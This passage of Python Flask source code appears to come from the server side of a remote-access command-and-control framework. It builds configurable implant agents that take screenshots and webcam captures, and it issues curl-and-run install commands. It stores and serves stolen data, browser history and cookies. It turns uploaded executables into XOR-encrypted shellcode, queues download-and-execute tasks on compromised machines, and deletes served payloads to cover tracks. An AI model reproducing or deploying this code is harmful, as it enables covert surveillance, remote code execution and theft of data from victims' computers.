            mimetype = 'application/json'
            download_name = f"{filename_val}_cookies.json"

        return Response(
            content,
            mimetype=mimetype,
            headers={
                'Content-Disposition': f'attachment; filename={download_name}'
            }
        )

    @app.route('/api/generate_agent', methods=['POST'])
    @login_required
    def generate_agent():
        
        try:
            data = request.get_json()
            if not data:
                return jsonify({"status": "error", "message": "No data provided"}), 400

            agents_dir = os.path.join(app.root_path, 'agents')
            os.makedirs(agents_dir, exist_ok=True)

            # Process kill date if enabled
            killdate_enabled = bool(data.get('enable_killdate', False))
            killdate_value = ""
            if killdate_enabled and data.get('killdate'):
                try:
                    # Convert from ISO format (YYYY-MM-DDTHH:MM) to our desired format (YYYY-MM-DD HH:MM)
                    dt = datetime.strptime(data['killdate'], "%Y-%m-%dT%H:%M")
                    killdate_value = dt.strftime("%Y-%m-%d %H:%M")
                except ValueError as e:
                    app.logger.warning(f"Invalid kill date format: {str(e)}")
                    killdate_enabled = False

            # Get server URL
            server_url = data.get('server_url', request.url_root).strip('/')

            config = {
                'checkin_interval': max(5, min(int(data.get('checkin_interval', 10)), 3600)),
                'server_url': server_url,
                'take_screenshots': bool(data.get('take_screenshots', True)),
                'screenshot_frequency': max(1, min(int(data.get('screenshot_frequency', 10)), 100)),
                'take_webcam': bool(data.get('take_webcam', False)),
                'webcam_frequency': max(1, min(int(data.get('webcam_frequency', 10)), 100)),
                'killdate_enabled': killdate_enabled,
                'killdate': killdate_value if killdate_enabled else "",
                'trusted_certificate': bool(data.get('trusted_certificate', False)),
                'file_logging': bool(data.get('file_logging', False)),
                'aes_key': CONFIG.aes_key.decode('latin-1'),  # Convert bytes to string for storage
                'aes_iv': CONFIG.aes_iv.decode('latin-1')     # Convert bytes to string for storage
            }

            # Save agent configuration to database
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            try:
                c.execute("ALTER TABLE agent_configurations ADD COLUMN file_logging INTEGER NOT NULL DEFAULT 0")
            except sqlite3.OperationalError:
                pass
            c.execute('''INSERT INTO agent_configurations
                         (checkin_interval, server_url, take_screenshots, screenshot_frequency, take_webcam, webcam_frequency, killdate_enabled, killdate, trusted_certificate, file_logging, aes_key, aes_iv, timestamp)
                         VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)''',
                      (config['checkin_interval'],
                       config['server_url'],
                       int(config['take_screenshots']),
                       config['screenshot_frequency'],
                       int(config['take_webcam']),
                       config['webcam_frequency'],
                       int(config['killdate_enabled']),
                       config['killdate'],
                       int(config['trusted_certificate']),
                       int(config['file_logging']),
                       config['aes_key'],
                       config['aes_iv'],
                       datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')))
            conn.commit()
            conn.close()

            try:
                from glycon.vaporlink import VAPORLINK_MANAGER
                VAPORLINK_MANAGER.sync_fqdn_from_url(config['server_url'])
            except Exception:
                pass

            template_path = os.path.join(app.root_path, 'templates', 'agent_template.py')
            if not os.path.exists(template_path):
                return jsonify({"status": "error", "message": "Agent template not found"}), 500

            with open(template_path, 'r') as f:
                template = f.read()

            agent_code = template.format(
                checkin_interval=config['checkin_interval'],
                server_url=config['server_url'],
                take_screenshots=str(config['take_screenshots']),
                screenshot_frequency=config['screenshot_frequency'],
                take_webcam=str(config['take_webcam']),
                webcam_frequency=config['webcam_frequency'],
                killdate_enabled=str(config['killdate_enabled']),
                killdate=config['killdate'] if config['killdate_enabled'] else "",
                file_logging=str(config['file_logging']),
                aes_key=repr(CONFIG.aes_key),  # Keep as bytes object
                aes_iv=repr(CONFIG.aes_iv),     # Keep as bytes object
                random=random
            )

            # Apply obfuscation
            #agent_code = _obfuscate_code(agent_code)

            agent_path = os.path.join(agents_dir, 'agent.py')
            with open(agent_path, 'w') as f:
                f.write(agent_code)

            # Generate download URLs and commands
            base_url = request.url_root.rstrip('/')
            download_url = f"{base_url}/a/d"
            command1 = f"curl -s {download_url} -o agent.py"
            command2 = f"python3 agent.py"

            return jsonify({
                "status": "success",
                "message": "Agent configuration saved",
                "config": config,
                "download_url": download_url,
                "command1": command1,
                "command2": command2
            })

        except Exception as e:
            app.logger.error(f"Error generating agent: {str(e)}")
            return jsonify({
                "status": "error",
                "message": f"Internal server error: {str(e)}"
            }), 500

    @app.route('/a/d')
    #@login_required
    def download_agent():
        agents_dir = os.path.join(app.root_path, 'agents')
        os.makedirs(agents_dir, exist_ok=True)
        agent_path = os.path.join(agents_dir, 'agent.py')
        template_path = os.path.join(app.root_path, 'templates', 'agent_template.py')

        # Auto-rebuild agent.py from agent_template.py if missing or if template is newer
        try:
            need_rebuild = not os.path.exists(agent_path) or (
                os.path.exists(template_path) and os.path.getmtime(template_path) > os.path.getmtime(agent_path)
            )
            if need_rebuild and os.path.exists(template_path):
                conn = sqlite3.connect(CONFIG.database)
                c = conn.cursor()
                try:
                    c.execute("ALTER TABLE agent_configurations ADD COLUMN file_logging INTEGER NOT NULL DEFAULT 0")
                except sqlite3.OperationalError:
                    pass
                c.execute(
                    """SELECT checkin_interval, server_url, take_screenshots, screenshot_frequency,
                              take_webcam, webcam_frequency, killdate_enabled, killdate, file_logging
                       FROM agent_configurations ORDER BY id DESC LIMIT 1"""
                )
                row = c.fetchone()
                conn.close()
                if row:
                    checkin_interval, server_url, take_ss, ss_freq, take_wc, wc_freq, kd_en, kd_val, file_log = row
                else:
                    checkin_interval = 10
                    server_url = request.url_root.rstrip('/')
                    take_ss, ss_freq = 1, 10
                    take_wc, wc_freq = 0, 10
                    kd_en, kd_val = 0, ""
                    file_log = 0
                with open(template_path, 'r') as f:
                    template = f.read()
                agent_code = template.format(
                    checkin_interval=checkin_interval,
                    server_url=server_url,
                    take_screenshots=str(bool(take_ss)),
                    screenshot_frequency=ss_freq,
                    take_webcam=str(bool(take_wc)),
                    webcam_frequency=wc_freq,
                    killdate_enabled=str(bool(kd_en)),
                    killdate=(kd_val or "") if kd_en else "",
                    file_logging=str(bool(file_log)),
                    aes_key=repr(CONFIG.aes_key),
                    aes_iv=repr(CONFIG.aes_iv),
                    random=random,
                )
                with open(agent_path, 'w') as f:
                    f.write(agent_code)
        except Exception as err:
            app.logger.error(f"Auto-rebuild of agent.py failed: {err}")

        if not os.path.exists(agent_path):
            return jsonify({"status": "error", "message": "Agent file not found"}), 404
        return send_from_directory(agents_dir, 'agent.py', as_attachment=True)
    
    @app.route('/a/p')
    #@login_required
    def download_python():
        agents_dir = os.path.join(app.root_path, 'agents')
        if not os.path.exists(os.path.join(agents_dir, 'p.zip')):
            return jsonify({"status": "error", "message": "p not found"}), 404
        return send_from_directory(agents_dir, 'p.zip', as_attachment=True)

    @app.route('/api/stolen_data/<int:data_id>', methods=['DELETE'])
    @login_required
    def delete_stolen_data(data_id):
        conn = None
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            
            c.execute("DELETE FROM stolen_data WHERE id=?", (data_id,))
            conn.commit()
            
            return jsonify({"status": "success"})
            
        except Exception as e:
            if conn:
                conn.rollback()
            return jsonify({"status": "error", "message": str(e)}), 500
        finally:
            if conn:
                conn.close()

    @app.route('/api/killdate_reached', methods=['POST'])
    def killdate_reached():
        conn = None
        try:
            if not request.data:
                return jsonify({"status": "error", "message": "No data provided"}), 400
                
            data = SecureComms.decrypt(request.data)
            if not data or 'agent_id' not in data:
                return jsonify({"status": "error", "message": "Invalid data format"}), 400
                
            app.logger.info(f"Killdate reached for agent {data['agent_id']}")
            
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            
            # Mark agent as dead in database
            c.execute('''UPDATE agents SET status='dead' WHERE id=?''',
                    (data['agent_id'],))
            
            conn.commit()
            
            # Notify clients
            socketio.emit('agent_dead', {
                'agent_id': data['agent_id'],
                'message': 'Killdate reached - agent self-destructed',
                'timestamp': data.get('timestamp', '')
            })
            
            return jsonify({"status": "success"})
            
        except Exception as e:
            app.logger.error(f"Error processing killdate: {str(e)}")
            if conn:
                conn.rollback()
            return jsonify({"status": "error", "message": str(e)}), 500
        finally:
            if conn:
                conn.close()

    @app.route('/api/shellcode', methods=['POST'])
    @login_required
    def generate_shellcode():
        try:
            entropy = request.form.get('entropy', '1')
            arch = request.form.get('arch', '64')
            args = request.form.get('args', '')
            agent_id = request.form.get('agent_id')
            shellcode_type = request.form.get('shellcodeType', 'file')
            raw_input_method = request.form.get('rawInputMethod', 'file')
            
            if not agent_id:
                return jsonify({"status": "error", "message": "Agent ID required"}), 400
                
            # Create temp directory
            temp_dir = tempfile.mkdtemp()
            shellcode = None
            
            if shellcode_type == 'file':
                if 'file' not in request.files:
                    return jsonify({"status": "error", "message": "No file provided"}), 400
                    
                file = request.files['file']
                if file.filename == '':
                    return jsonify({"status": "error", "message": "No file selected"}), 400
                
                if not file.filename.lower().endswith(('.exe', '.dll')):
                    raise Exception("Only EXE and DLL files are supported for shellcode generation")
                
                input_path = os.path.join(temp_dir, file.filename)
                file.save(input_path)

                # Generate unique output name
                random_value = str(uuid.uuid4())[:8]
                output_name = f"{os.path.splitext(file.filename)[0]}-{agent_id}-{random_value}"
                output_path = os.path.join(temp_dir, output_name + '.bin')

                # Build donut command
                args_str = str(args) if args else ''

                # Properly quote the volume mount path to handle spaces and special characters
                cmd = f'docker run --rm -v "{temp_dir}:/workdir" donut -e {entropy} -a {arch} -o /workdir/{output_name}.bin -f 1'

                if args_str:
                    cmd += f' -p "{args_str}"'

                cmd += f" -i /workdir/{file.filename}"

                # Run donut and properly handle the response
                try:
                    result = subprocess.run(cmd, shell=True, capture_output=True, text=True, check=True)
                    if result.returncode != 0:
                        raise Exception(f"Donut failed: {result.stderr}")
                    
                    if not os.path.exists(output_path):
                        raise Exception("Shellcode file was not generated")
                    
                    with open(output_path, 'rb') as f:
                        shellcode = f.read()
                except subprocess.CalledProcessError as e:
                    raise Exception(f"Donut execution failed: {e.stderr}")
            else:
                # Handle raw shellcode input
                if raw_input_method == 'file':
                    if 'file' not in request.files:
                        return jsonify({"status": "error", "message": "No file provided"}), 400
                        
                    file = request.files['file']
                    if file.filename == '':
                        return jsonify({"status": "error", "message": "No file selected"}), 400
                    
                    input_path = os.path.join(temp_dir, file.filename)
                    file.save(input_path)
                    with open(input_path, 'rb') as f:
                        shellcode = f.read()
                else:
                    hex_string = request.form.get('shellcodeHex', '').strip()
                    if not hex_string:
                        raise Exception("No hex shellcode provided")
                    try:
                        shellcode = bytes.fromhex(hex_string)
                    except ValueError as e:
                        raise Exception(f"Invalid hex string: {str(e)}")
            
            if not shellcode:
                raise Exception("No shellcode was generated or provided")

            # Generate random XOR key for encryption
            xor_key = secrets.token_bytes(32)  # 256-bit key

            # Encrypt shellcode with XOR
            def xor_encrypt(data, key):
                key_len = len(key)
                return bytes([data[i] ^ key[i % key_len] for i in range(len(data))])

            encrypted_shellcode = xor_encrypt(shellcode, xor_key)

            # Generate random filename for shellcode
            shellcode_name = f"shellcode_{uuid.uuid4().hex[:8]}.bin"
            shellcode_dir = os.path.join(app.root_path, 'shellcodes')
            os.makedirs(shellcode_dir, exist_ok=True)
            shellcode_path = os.path.join(shellcode_dir, shellcode_name)

            # Save encrypted shellcode to file
            with open(shellcode_path, 'wb') as f:
                f.write(encrypted_shellcode)
            
            # Determine server URL from agent_configurations
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            c.execute("SELECT server_url FROM agent_configurations ORDER BY timestamp DESC LIMIT 1")
            row = c.fetchone()
            conn.close()
            server_url = row[0] if row else request.url_root.rstrip('/')
            
            # Create task for agent first to get task_id
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()

            # First check if identical task already exists
            c.execute("""SELECT id FROM tasks
                        WHERE agent_id=? AND task_type='shellcode' AND status='pending'
                        ORDER BY created_at DESC LIMIT 1""",
                    (agent_id,))
            existing_task = c.fetchone()

            if existing_task:
                return jsonify({
                    "status": "error",
                    "message": "A pending shellcode task already exists for this agent"
                }), 400

            # Generate shellcode URL
            shellcode_url = f"{server_url}/api/download_shellcode/{shellcode_name}"

            # Create task first to get task_id
            runner_name = f"runner_{uuid.uuid4().hex[:8]}.py"
            runner_url = f"{server_url}/api/download_runner/{runner_name}"

            task_data = {
                'runner_url': runner_url,
                'execution_method': 'download_execute'
            }

            c.execute("INSERT INTO tasks VALUES (?, ?, ?, ?, ?, ?, ?)",
                    (None, agent_id, 'shellcode',
                    json.dumps(task_data),
                    'pending',
                    datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z'),
                    None))

            conn.commit()
            task_id = c.lastrowid
            conn.close()

            # Now generate runner script with the correct task_id
            callback_url = f"{server_url}/api/shellcode_output"
            app.logger.info(f"Generating runner script with task_id: {task_id}")
            runner_content = _generate_runner_script(shellcode_url, callback_url, xor_key, task_id)
            app.logger.info(f"Runner content length: {len(runner_content)}")
            runners_dir = os.path.join(app.root_path, 'runners')
            os.makedirs(runners_dir, exist_ok=True)
            runner_path = os.path.join(runners_dir, runner_name)

            with open(runner_path, 'w') as f:
                f.write(runner_content)

            # Debug: read back the file to verify task_id is in it
            with open(runner_path, 'r') as f:
                written_content = f.read()
                app.logger.info(f"Written runner script contains task_id: {'task_id' in written_content}")
                if 'task_id' in written_content:
                    # Find the line with task_id
                    lines = written_content.split('\n')
                    for line in lines:
                        if 'task_id' in line:
                            app.logger.info(f"Task ID line: {line.strip()}")
                            break
                # Find the line with task_id_value assignment
                lines = written_content.split('\n')
                for line in lines:
                    if 'task_id_value =' in line:
                        app.logger.info(f"Task ID value assignment: {line.strip()}")
                        break
            
            # Clean up temp files
            try:
                if 'input_path' in locals() and os.path.exists(input_path):
                    os.remove(input_path)
                if 'output_path' in locals() and os.path.exists(output_path):
                    os.remove(output_path)
                if os.path.exists(temp_dir):
                    os.rmdir(temp_dir)
            except Exception as e:
                app.logger.error(f"Error cleaning up temp files: {str(e)}")
            
        
            
            return jsonify({
                "status": "success",
                "task_id": task_id,
                "message": "Shellcode generated and task created",
                "runner_url": runner_url
            })
            
        except Exception as e:
            # Clean up temp files if they exist
            try:
                if 'input_path' in locals() and os.path.exists(input_path):
                    os.remove(input_path)
                if 'output_path' in locals() and os.path.exists(output_path):
                    os.remove(output_path)
                if 'temp_dir' in locals() and os.path.exists(temp_dir):
                    os.rmdir(temp_dir)
            except:
                pass
                
            return jsonify({
                "status": "error",
                "message": str(e)
            }), 500


    @app.route('/api/kill_agent', methods=['POST'])
    @login_required
    def kill_agent():
        conn = None
        try:
            data = request.get_json()
            if not data or 'agent_id' not in data:
                return jsonify({"status": "error", "message": "Agent ID required"}), 400
                
            agent_id = data['agent_id']
            
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            
            # Create a kill task that will force immediate termination
            task_data = {
                'force': True,
                'immediate': True,
                'method': 'kill_process',
                'retries': 3  # Number of times to retry killing
            }
            
            c.execute("INSERT INTO tasks VALUES (?, ?, ?, ?, ?, ?, ?)",
                    (None, agent_id, 'kill', 
                    json.dumps(task_data),
                    'pending', 
                    datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z'), 
                    None))
            
            conn.commit()
            task_id = c.lastrowid
            
            # Don't mark as dead immediately - wait for confirmation
            socketio.emit('agent_kill_initiated', {
                'agent_id': agent_id,
                'task_id': task_id,
                'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z'),
                'message': 'Kill command sent to agent'
            })
            
            return jsonify({
                "status": "success",
                "task_id": task_id,
                "message": f"Kill command sent to agent {agent_id}"
            })
            
        except Exception as e:
            if conn:
                conn.rollback()
            return jsonify({
                "status": "error",
                "message": str(e)
            }), 500
        finally:
            if conn:
                conn.close()

    @app.route('/api/upload_file', methods=['POST'])
    @login_required
    def upload_file():
        """Handle file upload to agent - creates a download task for the agent"""
        conn = None
        try:
            data = request.get_json()
            if not data:
                return jsonify({"status": "error", "message": "No JSON data provided"}), 400
            
            # Validate required fields
            required_fields = ['agent_id', 'filename', 'folder', 'data']
            if not all(field in data for field in required_fields):
                return jsonify({
                    "status": "error",
                    "message": f"Missing required fields: {required_fields}"
                }), 400
            
            agent_id = data['agent_id']
            filename = data['filename']
            folder = data['folder']
            file_data = data['data']
            file_size = data.get('size', 0)
            
            # Validate file size (max 50MB for transfer)
            max_size = 50 * 1024 * 1024  # 50MB
            if file_size > max_size:
                return jsonify({
                    "status": "error",
                    "message": f"File too large. Maximum size is {max_size // (1024*1024)}MB"
                }), 400
            
            app.logger.info(f"Creating upload task for agent {agent_id}: {filename} to {folder}")
            
            # Create task data for the agent
            task_data = {
                'filename': filename,
                'folder': folder,
                'data': file_data
            }
            
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            
            # Insert the download task
            c.execute("INSERT INTO tasks VALUES (?, ?, ?, ?, ?, ?, ?)",
                    (None, agent_id, 'download',
                    json.dumps(task_data),
                    'pending',
                    datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z'),
                    None))
            
            conn.commit()
            task_id = c.lastrowid
            conn.close()
            
            # Notify via websocket
            socketio.emit('new_task', {
                'task_id': task_id,
                'agent_id': agent_id,
                'task_type': 'download'
            })
            
            app.logger.info(f"Upload task created successfully: Task ID {task_id}")
            
            return jsonify({
                "status": "success",
                "task_id": task_id,
                "message": f"File upload task created for {filename} to {folder}"
            })
            
        except Exception as e:
            app.logger.error(f"Error creating upload task: {str(e)}")
            if conn:
                try:
                    conn.rollback()
                except:
                    pass
            return jsonify({
                "status": "error",
                "message": str(e)
            }), 500
        finally:
            if conn:
                conn.close()

    @app.route('/api/agent_terminated', methods=['POST'])
    def agent_terminated():
        conn = None
        try:
            if not request.data:
                return jsonify({"status": "error", "message": "No data provided"}), 400
                
            data = SecureComms.decrypt(request.data)
            agent_id = data.get('agent_id')
            
            if not agent_id:
                return jsonify({"status": "error", "message": "Agent ID required"}), 400
            
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            
            # Confirm agent termination
            c.execute("UPDATE agents SET status='dead', last_seen=? WHERE id=?",
                    (data.get('timestamp'), agent_id))
            
            conn.commit()
            
            # Notify clients
            socketio.emit('agent_terminated', {
                'agent_id': agent_id,
                'timestamp': data.get('timestamp'),
                'message': 'Agent confirmed terminated'
            })
            
            return jsonify({"status": "success"})
            
        except Exception as e:
            if conn:
                conn.rollback()
            return jsonify({
                "status": "error",
                "message": str(e)
            }), 500
        finally:
            if conn:
                conn.close()

    @app.route('/api/verify_termination', methods=['POST'])
    def verify_termination():
        try:
            if not request.data:
                return jsonify({"status": "error", "message": "No data provided"}), 400
                
            data = SecureComms.decrypt(request.data)
            agent_id = data.get('agent_id')
            
            if not agent_id:
                return jsonify({"status": "error", "message": "Agent ID required"}), 400
            
            # Try to ping the agent
            try:
                response = requests.post(
                    f"https://{data.get('last_known_ip')}/api/ping",
                    timeout=5,
                    verify=False
                )
                if response.status_code == 200:
                    return jsonify({
                        "status": "error",
                        "message": "Agent still responding",
                        "alive": True
                    })
            except:
                pass
            
            # If we get here, agent appears dead
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            
            c.execute("UPDATE agents SET status='dead' WHERE id=?", (agent_id,))
            conn.commit()
            
            socketio.emit('agent_confirmed_dead', {
                'agent_id': agent_id,
                'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z'),
                'message': 'Agent termination confirmed'
            })
            
            return jsonify({
                "status": "success",
                "alive": False,
                "message": "Agent termination confirmed"
            })
            
        except Exception as e:
            return jsonify({
                "status": "error",
                "message": str(e)
            }), 500
        finally:
            if 'conn' in locals():
                conn.close()

    @app.route('/api/check_agent_status', methods=['POST'])
    def check_agent_status():
        # First verify the monitor token
        auth_header = request.headers.get('Authorization')
        if auth_header and auth_header.startswith('Bearer '):
            token = auth_header.split(' ')[1]
            if token == CONFIG.monitor_token:
                # Bypass authentication for monitor
                pass
            else:
                return jsonify({"status": "error", "message": "Invalid token"}), 401
        else:
            # Apply login_required for non-monitor requests
            if not current_user.is_authenticated:
                return jsonify({"status": "error", "message": "Authentication required"}), 401
        
        conn = None
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            
            # Get current time
            now = datetime.now()
            
            # Get all agents that haven't checked in within 10x their checkin interval
            c.execute('''
                SELECT id, last_seen, checkin_interval 
                FROM agents 
                WHERE status = 'online'
            ''')
            
            agents = c.fetchall()
            inactive_agents = []
            
            for agent in agents:
                agent_id, last_seen_str, checkin_interval = agent
                
                # Clean up the datetime string by stripping whitespace
                last_seen_str = last_seen_str.strip()
                
                try:
                    # Try parsing with timezone first
                    last_seen = datetime.strptime(last_seen_str, '%Y-%m-%d %H:%M:%S %Z')
                except ValueError:
                    try:
                        # Fall back to parsing without timezone if that fails
                        last_seen = datetime.strptime(last_seen_str, '%Y-%m-%d %H:%M:%S')
                    except ValueError as e:
                        app.logger.error(f"Error parsing last_seen for agent {agent_id}: {str(e)}")
                        continue
                
                time_diff = (now - last_seen).total_seconds()

                if checkin_interval is None:
                    checkin_interval = 10

                # Mark as inactive if last seen > 10x checkin interval
                if time_diff > checkin_interval * 10:
                    c.execute('''
                        UPDATE agents 
                        SET status = 'inactive' 
                        WHERE id = ?
                    ''', (agent_id,))
                    inactive_agents.append(agent_id)
            
            conn.commit()
            
            if inactive_agents:
                # Notify clients via websocket
                socketio.emit('agents_inactive', {
                    'agent_ids': inactive_agents,
                    'message': 'Agents marked as inactive due to missed checkins'
                })
            
            return jsonify({
                "status": "success",
                "inactive_agents": inactive_agents
            })
            
        except Exception as e:
            app.logger.error(f"Error in check_agent_status: {str(e)}")
            if conn:
                conn.rollback()
            return jsonify({
                "status": "error",
                "message": str(e)
            }), 500
        finally:
            if conn:
                conn.close()

    

    @app.route('/api/download_runner/<string:runner_name>')
    def download_runner(runner_name):
        import threading
        import time
        runners_dir = os.path.join(app.root_path, 'runners')
        runner_path = os.path.join(runners_dir, runner_name)
        
        if not os.path.exists(runner_path):
            return jsonify({"status": "error", "message": "Runner not found"}), 404
        
        response = send_from_directory(runners_dir, runner_name, as_attachment=True)
        
        def delete_file_later(path, delay=10):
            def delayed_delete():
                time.sleep(delay)
                try:
                    if os.path.exists(path):
                        os.remove(path)
                except Exception as e:
                    app.logger.error(f"Error deleting runner file {path}: {str(e)}")
            threading.Thread(target=delayed_delete).start()
        
        delete_file_later(runner_path)
        return response
    
    @app.route('/api/download_shellcode/<string:shellcode_name>')
    def download_shellcode(shellcode_name):
        import threading
        import time
        shellcode_dir = os.path.join(app.root_path, 'shellcodes')
        shellcode_path = os.path.join(shellcode_dir, shellcode_name)

        if not os.path.exists(shellcode_path):
            return jsonify({"status": "error", "message": "Shellcode not found"}), 404

        response = send_from_directory(shellcode_dir, shellcode_name, as_attachment=True)

        def delete_file_later(path, delay=300):  # Increased delay to 5 minutes for large files
            def delayed_delete():
                time.sleep(delay)
                try:
                    if os.path.exists(path):
                        os.remove(path)
                except Exception as e:
                    app.logger.error(f"Error deleting shellcode file {path}: {str(e)}")
            threading.Thread(target=delayed_delete).start()

        delete_file_later(shellcode_path)
        return response

    @app.route('/api/browser_history', methods=['GET'])
    @login_required
    def get_browser_history():
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()

            c.execute('''
                SELECT id, agent_id, browser, profile, url, title, visit_count, last_visit_time, timestamp
                FROM browser_history
                ORDER BY timestamp DESC
                LIMIT 1000
            ''')

            history = []
            for row in c.fetchall():
                history.append({
                    'id': row[0],
                    'agent_id': row[1],
                    'browser': row[2],
                    'profile': row[3] or '',
                    'url': row[4],
                    'title': row[5] or '',
                    'visit_count': row[6] or 0,
                    'last_visit_time': row[7] or 0,
                    'timestamp': row[8]
                })

            conn.close()

            return jsonify({
                'status': 'success',
                'history': history
            })

        except Exception as e:
            app.logger.error(f"Error fetching browser history: {str(e)}")
            return jsonify({
                'status': 'error',
                'message': str(e)
            }), 500

    # IP Whitelist Management API Endpoints
    @app.route('/api/ip_whitelist', methods=['GET'])
    @login_required
    def get_ip_whitelist():
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()

            # Ensure table exists and has default entries
            c.execute('''
                CREATE TABLE IF NOT EXISTS ip_whitelist (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    ip_range TEXT NOT NULL UNIQUE,
                    description TEXT,
                    enabled INTEGER NOT NULL DEFAULT 1
                )
            ''')

            c.execute("SELECT id, ip_range, description, enabled FROM ip_whitelist ORDER BY id")
            rows = c.fetchall()
            conn.close()

            whitelist = [{
                'id': row[0],
                'ip_range': row[1],
                'description': row[2],
                'enabled': bool(row[3])
            } for row in rows]

            return jsonify({'status': 'success', 'whitelist': whitelist})
        except Exception as e:
            app.logger.error(f"Error fetching IP whitelist: {str(e)}")
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/ip_whitelist', methods=['POST'])
    @login_required
    def add_ip_whitelist():
        try:
            data = request.get_json()
            if not data or 'ip_range' not in data:
                return jsonify({'status': 'error', 'message': 'ip_range required'}), 400

            ip_range = data['ip_range'].strip()
            description = data.get('description', '').strip()

            try:
                ipaddress.ip_network(ip_range, strict=False)
            except ValueError:
                return jsonify({'status': 'error', 'message': 'Invalid IP range format'}), 400

            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()

            c.execute("SELECT id FROM ip_whitelist WHERE ip_range=?", (ip_range,))
            existing = c.fetchone()
            if existing:
                conn.close()
                return jsonify({'status': 'error', 'message': 'IP range already exists in whitelist'}), 400

            c.execute("INSERT INTO ip_whitelist (ip_range, description, enabled) VALUES (?, ?, ?)",
                      (ip_range, description, 1))
            conn.commit()
            whitelist_id = c.lastrowid
            conn.close()

            return jsonify({'status': 'success', 'message': 'IP range added to whitelist', 'id': whitelist_id})
        except Exception as e:
            app.logger.error(f"Error adding IP to whitelist: {str(e)}")
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/ip_whitelist/<int:whitelist_id>', methods=['PUT'])
    @login_required
    def update_ip_whitelist(whitelist_id):
        try:
            data = request.get_json()
            if not data:
                return jsonify({'status': 'error', 'message': 'No data provided'}), 400

            ip_range = data.get('ip_range', '').strip()
            description = data.get('description', '').strip()

            if ip_range:
                try:
                    ipaddress.ip_network(ip_range, strict=False)
                except ValueError:
                    return jsonify({'status': 'error', 'message': 'Invalid IP range format'}), 400

            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()

            c.execute("SELECT id FROM ip_whitelist WHERE id=?", (whitelist_id,))
            if not c.fetchone():
                conn.close()
                return jsonify({'status': 'error', 'message': 'Whitelist entry not found'}), 404

            enabled = data.get('enabled', True)
            if ip_range and description:
                c.execute("UPDATE ip_whitelist SET ip_range=?, description=?, enabled=? WHERE id=?",
                          (ip_range, description, int(enabled), whitelist_id))
            elif ip_range:
                c.execute("UPDATE ip_whitelist SET ip_range=?, enabled=? WHERE id=?", (ip_range, int(enabled), whitelist_id))
            elif description:
                c.execute("UPDATE ip_whitelist SET description=?, enabled=? WHERE id=?", (description, int(enabled), whitelist_id))
            else:
                c.execute("UPDATE ip_whitelist SET enabled=? WHERE id=?", (int(enabled), whitelist_id))

            conn.commit()
            conn.close()

            return jsonify({'status': 'success', 'message': 'IP whitelist entry updated'})
        except Exception as e:
            app.logger.error(f"Error updating IP whitelist: {str(e)}")
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/ip_whitelist/<int:whitelist_id>', methods=['DELETE'])
    @login_required
    def delete_ip_whitelist(whitelist_id):
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            c.execute("DELETE FROM ip_whitelist WHERE id=?", (whitelist_id,))
            deleted = c.rowcount
            conn.commit()
            conn.close()

            if deleted == 0:
                return jsonify({'status': 'error', 'message': 'Whitelist entry not found'}), 404

            return jsonify({'status': 'success', 'message': 'IP range deleted from whitelist'})
        except Exception as e:
            app.logger.error(f"Error deleting IP from whitelist: {str(e)}")
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/blocked_logs', methods=['GET'])
    @login_required
    def get_blocked_logs():
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()

            c.execute('''
                CREATE TABLE IF NOT EXISTS blocked_logs (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    first_seen TEXT NOT NULL,
                    last_seen TEXT NOT NULL,
                    ip TEXT NOT NULL UNIQUE,
                    count INTEGER NOT NULL DEFAULT 1
                )
            ''')

            c.execute("SELECT id, first_seen, last_seen, ip, count FROM blocked_logs ORDER BY last_seen DESC LIMIT 100")
            rows = c.fetchall()
            conn.close()

            logs = [{
                'id': row[0],
                'first_seen': row[1],
                'last_seen': row[2],
                'ip': row[3],
                'count': row[4]
            } for row in rows]

            return jsonify({'status': 'success', 'logs': logs})
        except Exception as e:
            app.logger.error(f"Error fetching blocked logs: {str(e)}")
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/blocked_logs/<int:log_id>/add_to_whitelist', methods=['POST'])
    @login_required
    def add_blocked_ip_to_whitelist(log_id):
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()

            c.execute("SELECT ip FROM blocked_logs WHERE id=?", (log_id,))
            row = c.fetchone()
            if not row:
                conn.close()
                return jsonify({'status': 'error', 'message': 'Log entry not found'}), 404

            ip = row[0]

            c.execute("SELECT id FROM ip_whitelist WHERE ip_range=?", (ip,))
            if c.fetchone():
                conn.close()
                return jsonify({'status': 'error', 'message': 'IP already in whitelist'}), 400

            c.execute("INSERT INTO ip_whitelist (ip_range, description, enabled) VALUES (?, ?, ?)",
                      (ip, f'Added from blocked log {log_id}', 1))
            conn.commit()
            whitelist_id = c.lastrowid
            conn.close()

            return jsonify({'status': 'success', 'whitelist_id': whitelist_id})
        except Exception as e:
            app.logger.error(f"Error adding blocked IP to whitelist: {str(e)}")
            return jsonify({'status': 'error', 'message': str(e)}), 500

